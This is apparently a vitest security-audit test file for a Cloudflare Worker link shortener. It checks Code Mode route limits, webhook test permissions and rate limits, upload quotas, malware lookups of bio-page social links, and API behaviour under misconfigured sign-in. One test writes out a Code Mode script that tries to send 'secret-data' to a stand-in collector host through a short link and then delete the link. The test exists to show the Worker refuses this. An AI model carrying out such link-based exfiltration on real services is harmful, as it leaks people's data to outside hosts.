// The second audit of December 2026: what Code Mode can make the Worker send,
// who may test a webhook, limits on uploads and on requests to other servers,
// a bio page's social links as destinations, and API access while the sign-in
// configuration is broken.

import { env } from "cloudflare:test";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import socialsMigration from "../migrations/0056_bio_social_links.sql?raw";
import { bioUrls, validateBio, type BioPage } from "../src/shared/bio";
import type { ConnectionDTO, SiteDTO } from "../src/shared/sites";
import type { LinkChecksDTO, LinkDTO, LinkListItem, WebhookDeliveryDTO } from "../src/shared/types";
import { nowSec } from "../src/worker/db";
import { checkUnsafeBacklog, pruneSaltsAndBudget } from "../src/worker/health";
import { CODE_ROUTES } from "../src/worker/mcp-code";
import { FREE } from "../src/worker/plan";
import { API, bearer, call, json, resetData, skipWaits } from "./helpers";
import { addKey, addUser, adminCall } from "./people";

const HOOK = "https://hooks.example.com/shorthop";
const REFUSE = { limit: async () => ({ success: false }) } as RateLimit;
/** Lookups at the security DNS on (they're off in tests). */
const DNS_ON = { SAFETY_DNS: "" } as Partial<Env>;

/** Requests that left the Worker, and host names asked at the security DNS. */
let out: string[];
let asked: string[];

beforeEach(async () => {
  await resetData();
  out = [];
  asked = [];
  const real = globalThis.fetch;
  vi.spyOn(globalThis, "fetch").mockImplementation(async (input, init) => {
    const url = new URL(String(input instanceof Request ? input.url : input));
    if (url.hostname === "security.cloudflare-dns.com") {
      const name = url.searchParams.get("name") ?? "";
      asked.push(name);
      const bad = name.startsWith("phish.");
      return Response.json({ Status: 0, Answer: [{ name, type: 1, data: bad ? "0.0.0.0" : "93.184.215.14" }] });
    }
    if (url.protocol === "https:") {
      out.push(url.href);
      return url.hostname === "api.stripe.com" ? Response.json({ has_more: false, data: [] }) : new Response("ok");
    }
    return real(input, init);
  });
});
afterEach(() => vi.restoreAllMocks());

const settingsRows = async (prefix: string) => (await env.DB.prepare("SELECT key FROM settings WHERE key LIKE ? ORDER BY key").bind(`${prefix}%`).all<{ key: string }>()).results.map((r) => r.key);

describe("what Code Mode can make the Worker send", () => {
  const run = async (code: string) => {
    const res = await call(`${API}/mcp/code`, json({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name: "execute", arguments: { code } } }), DNS_ON);
    const { result } = await res.json<{ result: { content: { text: string }[]; isError?: boolean } }>();
    return { isError: result.isError ?? false, text: result.content[0]!.text };
  };
  const request = (method: string, path: string, body?: unknown) => `codemode.request(${JSON.stringify({ method, path, body })})`;

  it("has no route that calls an address right away, or exports people's details as a file", async () => {
    const routes = [
      ["POST", "/checks/recheck"],
      ["POST", "/checks/links/sh.example/x"],
      ["POST", "/webhooks/1/test"],
      ["POST", "/webhooks/deliveries/dlv_link0123456789ab/redeliver"],
      ["GET", "/sites/abc/payments.csv"],
      ["POST", "/sites/abc/payments/search.csv"],
    ] as const;
    for (const [method, path] of routes) {
      expect(CODE_ROUTES.find((r) => r.method === method && r.pattern.test(path))?.key, path).toBeUndefined();
      const r = await run(`async () => ${request(method, path, {})}`);
      expect(r, path).toMatchObject({ isError: true, text: expect.stringContaining("isn't part of the API Code Mode can use") });
    }
    // What was found, and what was sent, can still be read.
    for (const key of ["GET /checks", "GET /checks/links/:domain/:slug", "GET /webhooks/:id/deliveries", "GET /sites/:id/payments"]) expect(CODE_ROUTES.map((r) => r.key)).toContain(key);
  });

  it("can't use a link to send data out and remove it again in the same run", async () => {
    const r = await run(`async () => {
      const made = await ${request("POST", "/links", { slug: "drop", target: "https://collector.example/?d=secret-data" })};
      const check = await ${request("POST", "/checks/links/sh.example/drop")}.catch((e) => "refused");
      const gone = await ${request("DELETE", "/links/sh.example/drop")};
      return [made.status, check, gone.status];
    }`);
    expect(JSON.parse(r.text)).toEqual({ result: [201, "refused", 200] });
    expect(out).toEqual([]);
    expect(asked).toEqual([]);
  });

  it("leaves the host names of links it writes to the cron, however they're written", async () => {
    const r = await run(`async () => {
      const s = [];
      s.push((await ${request("POST", "/links", { slug: "made", target: "https://data1.collector.example/" })}).status);
      s.push((await ${request("PATCH", "/links/sh.example/made", { target: "https://data2.collector.example/" })}).status);
      s.push((await ${request("POST", "/import", { rows: [{ slug: "imported", target: "https://data3.collector.example/" }] })}).status);
      const { body } = await ${request("GET", "/links/sh.example/made/history")};
      s.push((await codemode.request({ method: "POST", path: "/links/sh.example/made/history/" + body.versions.at(-1).id + "/restore", body: {} })).status);
      s.push((await ${request("DELETE", "/links/sh.example/imported")}).status);
      s.push((await ${request("POST", "/deleted/sh.example/imported/restore")}).status);
      return s;
    }`);
    expect(r.isError, r.text).toBe(false);
    const statuses = (JSON.parse(r.text) as { result: number[] }).result;
    expect(statuses.every((s) => s >= 200 && s < 300), r.text).toBe(true);
    expect(asked).toEqual([]);
    const { results } = await env.DB.prepare("SELECT slug, unsafe_at FROM links ORDER BY slug").all();
    expect(results).toEqual([{ slug: "imported", unsafe_at: null }, { slug: "made", unsafe_at: null }]);
  });

  it("still has them looked up, by the cron, and other callers' at once", async () => {
    await run(`async () => ${request("POST", "/links", { slug: "bad", target: "https://phish.code-mode.example/" })}`);
    expect(await env.LINKS.get("sh.example/bad", "json")).not.toHaveProperty("w");
    expect(await checkUnsafeBacklog({ ...env, ...DNS_ON } as Env, 10)).toEqual({ checked: 1, flagged: 1, unknown: 0 });
    expect(await env.LINKS.get("sh.example/bad", "json")).toMatchObject({ w: 1 });

    asked = [];
    await call(`${API}/links`, json({ slug: "own", target: "https://fine.by-hand.example/" }), DNS_ON);
    expect(asked).toEqual(["fine.by-hand.example"]);
  });
});

describe("sending webhooks on request", () => {
  const SETTINGS_ONLY = "settings@example.com";
  const addHook = async (events: string[]) => (await (await call(`${API}/webhooks`, json({ url: HOOK, events }))).json<{ id: number }>()).id;
  const test = (id: number) => call(`${API}/webhooks/${id}/test`, { method: "POST", headers: bearer });
  const again = (id: string, extra: Partial<Env> = {}) => call(`${API}/webhooks/deliveries/${id}/redeliver`, { method: "POST", headers: bearer }, extra);
  const store = (id: string, hook: number, at: number) =>
    env.DB.prepare("INSERT INTO webhook_deliveries (id, webhook_id, event_id, event_type, payload, status, created_at) VALUES (?1, ?2, 'e', 'link.created', '{}', 'delivered', ?3)").bind(id, hook, at);

  it("takes the permission for the webhook's events to test it", async () => {
    await addUser(SETTINGS_ONLY, "user", ["settings.manage"]);
    const payments = await addHook(["site.payment", "link.created"]);
    const res = await adminCall(SETTINGS_ONLY, `/webhooks/${payments}/test`, { method: "POST" });
    expect(res.status).toBe(403);
    expect((await res.json<{ error: string }>()).error).toContain("site.payment");
    expect(out).toEqual([]);

    const plain = await addHook(["link.created"]);
    expect((await adminCall(SETTINGS_ONLY, `/webhooks/${plain}/test`, { method: "POST" })).status).toBe(200);
    // The refused one didn't use up the wait of those who may.
    expect((await test(payments)).status).toBe(200);
    expect(out).toEqual([HOOK, HOOK]);
  });

  it("waits a few seconds between tests of one webhook", async () => {
    const id = await addHook(["link.created"]);
    const other = await addHook(["link.created"]);
    const answers = await Promise.all([1, 2, 3, 4].map(() => test(id)));
    expect(answers.map((r) => r.status).sort()).toEqual([200, 429, 429, 429]);
    expect((await test(other)).status).toBe(200);
    expect(out).toHaveLength(2);
    expect(await env.DB.prepare("SELECT COUNT(*) AS n FROM webhook_deliveries").first("n")).toBe(2);
    await skipWaits();
    expect((await test(id)).status).toBe(200);
    // An invented id leaves nothing behind.
    expect((await test(999)).status).toBe(404);
    expect(await settingsRows("send_at:")).toEqual([`send_at:hook:${id}`]);
  });

  it("sends a delivery again once in a few seconds, others right after it, and a limited number a minute", async () => {
    const id = await addHook(["link.created"]);
    await env.DB.batch([store("dlv_aaaaaaaaaaaaaaaa", id, 1), store("dlv_bbbbbbbbbbbbbbbb", id, 2)]);
    expect((await again("dlv_aaaaaaaaaaaaaaaa")).status).toBe(200);
    expect((await again("dlv_aaaaaaaaaaaaaaaa")).status).toBe(429);
    expect((await again("dlv_bbbbbbbbbbbbbbbb")).status).toBe(200);
    expect(out).toHaveLength(2);
    await skipWaits();
    expect((await again("dlv_bbbbbbbbbbbbbbbb", { PUBLIC_LIMITER: REFUSE })).status).toBe(429);
    expect(out).toHaveLength(2);
  });

  it("answers with the delivery also when it's older than the log's latest 100", async () => {
    const id = await addHook(["link.created"]);
    await env.DB.batch([store("dlv_old0000000000000", id, 1), ...Array.from({ length: 101 }, (_, i) => store(`dlv_${String(i).padStart(16, "0")}`, id, 100 + i))]);
    const res = await again("dlv_old0000000000000");
    expect(res.status).toBe(200);
    expect((await res.json<{ delivery?: WebhookDeliveryDTO }>()).delivery).toMatchObject({ id: "dlv_old0000000000000", status: "delivered", attempts: 1 });
  });

  it("forgets the waits after a day", async () => {
    const now = nowSec();
    await env.DB.batch([
      env.DB.prepare("INSERT INTO settings (key, value) VALUES ('send_at:hook:1', ?1), ('send_at:import:pc_old', ?1), ('check_now:old', ?1)").bind(String(now - 90_000)),
      env.DB.prepare("INSERT INTO settings (key, value) VALUES ('send_at:hook:2', ?1), ('send_later', '1')").bind(String(now)),
    ]);
    await pruneSaltsAndBudget(env, new Date());
    expect(await settingsRows("send_")).toEqual(["send_at:hook:2", "send_later"]);
    expect(await settingsRows("check_now:")).toEqual([]);
  });
});

describe("asking a payment provider", () => {
  it("waits between checks and between starts of an import, but not between an import's pages", async () => {
    const site = await (await call(`${API}/sites`, json({ name: "Shop", domains: ["shop.example.org"] }))).json<SiteDTO>();
    const conn = await (await call(`${API}/sites/${site.id}/connections`, json({ provider: "stripe", apiKey: "rk_test_123" }))).json<ConnectionDTO>();
    const ask = async (what: string, body: unknown, extra: Partial<Env> = {}) => (await call(`${API}/sites/${site.id}/connections/${conn.id}/${what}`, json(body), extra)).status;

    expect(await ask("check", {})).toBe(200);
    const once = out.length;
    expect(await ask("check", {})).toBe(429);
    expect(out).toHaveLength(once);

    expect(await ask("import", { days: 30 })).toBe(200);
    expect(await ask("import", { days: 30 })).toBe(429);
    const started = out.length;
    // Whether a cursor is a good one is the provider module's business; what matters here is that it isn't held back.
    for (let i = 0; i < 3; i++) expect(await ask("import", { days: 30, cursor: "invoices:" })).not.toBe(429);
    const paged = out.length;
    expect(await ask("import", { days: 30, cursor: "invoices:" }, { COLLECT_LIMITER: REFUSE })).toBe(429);
    expect(out).toHaveLength(paged);
    expect(paged).toBeGreaterThanOrEqual(started);
  });
});

describe("image uploads", () => {
  const png = () => {
    const b = new Uint8Array(64);
    b.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52]);
    return b;
  };
  const upload = (extra: Partial<Env> = { WORKERS_PLAN: "free" } as Partial<Env>) => call(`${API}/previews/images`, { method: "POST", headers: { ...bearer, "Content-Type": "image/png" }, body: png() }, extra);
  const stored = async () => (await env.LINKS.list({ prefix: "og:" })).keys.length;

  it("are limited per person a minute, the 404 page's image too", async () => {
    expect((await upload({ PUBLIC_LIMITER: REFUSE })).status).toBe(429);
    expect(await stored()).toBe(0);
    const form = new FormData();
    form.set("file", new File([png()], "a.png", { type: "image/png" }));
    expect((await call(`${API}/settings/not-found/image`, { method: "PUT", headers: bearer, body: form }, { PUBLIC_LIMITER: REFUSE })).status).toBe(429);
  });

  it("can't use up the day's KV writes, which links are saved with", async () => {
    const fill = (n: number, at: number) =>
      env.DB.prepare("INSERT INTO preview_images (key, created_at, bytes) SELECT 'k' || ?2 || '-' || value || '.png', ?2, 1 FROM json_each(?1)").bind(JSON.stringify(Array.from({ length: n }, (_, i) => i)), at).run();
    // Older uploads don't count.
    await fill(FREE.uploadsPerDay, nowSec() - 90_000);
    await fill(FREE.uploadsPerDay - 1, nowSec() - 60);
    expect((await upload()).status).toBe(201);
    const full = await upload();
    expect(full.status).toBe(429);
    expect((await full.json<{ error: string }>()).error).toContain(`${FREE.uploadsPerDay} images`);
    expect(await stored()).toBe(1);
    expect((await upload({ WORKERS_PLAN: "paid" } as Partial<Env>)).status).toBe(201);
    // Links are still saved.
    expect((await call(`${API}/links`, json({ slug: "a", target: "https://example.com/" }))).status).toBe(201);
  });
});

describe("a bio page's social links are destinations", () => {
  const page = (socials: BioPage["socials"], blocks: BioPage["blocks"] = []): BioPage => ({ name: "Me", text: "", avatarKey: null, theme: "auto", accent: "#6554c0", blocks, socials });
  const create = (slug: string, bio: BioPage, extra: Record<string, unknown> = {}) => call(`${API}/links`, json({ slug, target: "https://example.com/", bio, ...extra }), DNS_ON);

  it("looks them up as malware, and warns before the page", async () => {
    const res = await create("me", page([{ network: "website", url: "https://phish.social.example/" }, { network: "email", url: "mailto:me@example.com" }]));
    expect(res.status).toBe(201);
    expect((await res.json<{ link: LinkDTO }>()).link.unsafe).toBe("flagged");
    expect(asked).toContain("phish.social.example");
    expect(await env.LINKS.get("sh.example/me", "json")).toMatchObject({ w: 1 });
  });

  it("checks them like its buttons, but not an email address", async () => {
    const dead = "https://dead.social.example/me";
    await create("me", page([{ network: "github", url: dead }, { network: "email", url: "mailto:me@example.com" }], [{ label: "Go", url: "https://example.com/button" }]), { monitor: true });
    const { results } = await env.DB.prepare("SELECT url FROM link_destinations WHERE slug = 'me' ORDER BY url").all<{ url: string }>();
    expect(results.map((r) => r.url)).toEqual([dead, "https://example.com/", "https://example.com/button"]);
    const bio = JSON.parse((await env.DB.prepare("SELECT bio FROM links WHERE slug = 'me'").first<string>("bio"))!) as BioPage;
    expect(bioUrls(bio)).toEqual(["https://example.com/button", dead]);

    const now = nowSec();
    await env.DB.prepare("INSERT INTO target_checks (target, status, http_status, problem, fails, checked_at, since, next_at) VALUES (?1, 'down', 404, 'not_found', 3, ?2, ?2, ?2)").bind(dead, now).run();
    const { items } = await (await call(`${API}/checks`, { headers: bearer })).json<LinkChecksDTO>();
    expect(items.find((i) => i.target === dead)!.links).toMatchObject([{ slug: "me", part: "bio" }]);
    const { links } = await (await call(`${API}/links`, { headers: bearer })).json<{ links: LinkListItem[] }>();
    expect(links[0]!.check).toMatchObject({ state: "down", httpStatus: 404 });
  });

  it("follow the rules of a link's destination, and say which one they break", () => {
    const problem = (url: string) => {
      const r = validateBio(page([{ network: "website", url }]), { selfHosts: ["sh.example"] });
      return r.ok ? null : r.problems[0]!.message;
    };
    expect(problem("https://example.com/me")).toBeNull();
    expect(problem("http://example.com/me")).toMatch(/full https:\/\/ address/);
    expect(problem("https://user:pass@example.com/")).toMatch(/username or password/);
    expect(problem("https://sh.example/me")).toMatch(/add your short link as a button/);
    expect(problem("https://www.sh.example/me")).toMatch(/add your short link as a button/);
  });

  it("has pages saved before the update looked up again, and only those", async () => {
    await create("social", page([{ network: "website", url: "https://fine.social.example/" }]));
    await create("trusted", page([{ network: "website", url: "https://fine.social.example/" }]));
    await create("email", page([{ network: "email", url: "mailto:me@example.com" }]));
    await create("plain", page([], [{ label: "Go", url: "https://example.com/button" }]));
    await env.DB.batch([
      env.DB.prepare("UPDATE links SET unsafe = 2 WHERE slug = 'trusted'"),
      env.DB.prepare("INSERT INTO links (domain, slug, target, bio, unsafe_at, created_at, updated_at) VALUES ('sh.example', 'broken', 'https://example.com/', '{not json', 5, 1, 1)"),
    ]);
    const again = socialsMigration.split(";").map((s) => s.replace(/--.*$/gm, "").trim()).find((s) => s.startsWith("UPDATE links"))!;
    await env.DB.prepare(again).run();
    const { results } = await env.DB.prepare("SELECT slug FROM links WHERE unsafe_at IS NULL ORDER BY slug").all<{ slug: string }>();
    expect(results.map((r) => r.slug)).toEqual(["social", "trusted"]);
    await checkUnsafeBacklog({ ...env, ...DNS_ON } as Env, 10);
    expect(await env.DB.prepare("SELECT unsafe FROM links WHERE slug = 'trusted'").first("unsafe")).toBe(2);
  });
});

describe("the API while sign-in is misconfigured", () => {
  const ANA = "ana@example.com";
  const links = (headers: Record<string, string>, extra: Partial<Env> = {}) => call(`${API}/links`, { headers: { "CF-Connecting-IP": "203.0.113.9", ...headers } }, extra);
  const failures = () => env.DB.prepare("SELECT COUNT(*) AS n FROM auth_failures").first("n");

  it("lets nothing in with a typo in ADMIN_AUTH, and counts no key as wrong", async () => {
    await addUser(ANA, "user", ["api.use", "stats.view", "links.edit"]);
    const ana = (await addKey(ANA, ["stats.view", "links.edit"])).auth;
    const owner = (await addKey("owner@example.com", ["links.edit"])).auth;
    expect((await links(ana)).status).toBe(200);
    for (const mode of ["locked", "off", "Password", "access"]) {
      for (const headers of [ana, owner, bearer]) {
        const res = await links(headers, { ADMIN_AUTH: mode } as Partial<Env>);
        expect(res.status, mode).toBe(500);
        expect((await res.json<{ error: string }>()).error).toContain("ADMIN_AUTH must be");
      }
    }
    expect(await failures()).toBe(0);
  });

  it("keeps personal keys waiting while Access is on but not set up; the operator's own token still works", async () => {
    await addUser(ANA, "user", ["api.use", "stats.view", "links.edit"]);
    const keys = [(await addKey(ANA, ["links.edit"])).auth, (await addKey("owner@example.com", ["links.edit"])).auth];
    for (const missing of [{ ACCESS_AUD: "" }, { ACCESS_TEAM_DOMAIN: "" }] as Partial<Env>[]) {
      for (const auth of keys) expect((await links(auth, missing)).status).toBe(500);
    }
    expect((await links(bearer, { ACCESS_AUD: "", ACCESS_TEAM_DOMAIN: "" })).status).toBe(200);
    expect(await failures()).toBe(0);
    // Local development has neither.
    const local = await call("http://localhost:5173/api/links", { headers: keys[0]! }, { DEV_AUTH_BYPASS: "1", ACCESS_AUD: "", ACCESS_TEAM_DOMAIN: "" });
    expect(local.status).toBe(200);
  });

  it("refuses the key of someone without a password, whether or not an invite waits for them", async () => {
    await addUser(ANA, "user", ["api.use", "stats.view", "links.edit"]);
    const { auth } = await addKey(ANA, ["links.edit"]);
    expect((await links(auth)).status).toBe(200);
    await env.DB.prepare("UPDATE users SET password_hash = NULL, invite_hash = NULL WHERE email = ?").bind(ANA).run();
    expect((await links(auth)).status).toBe(401);
  });
});
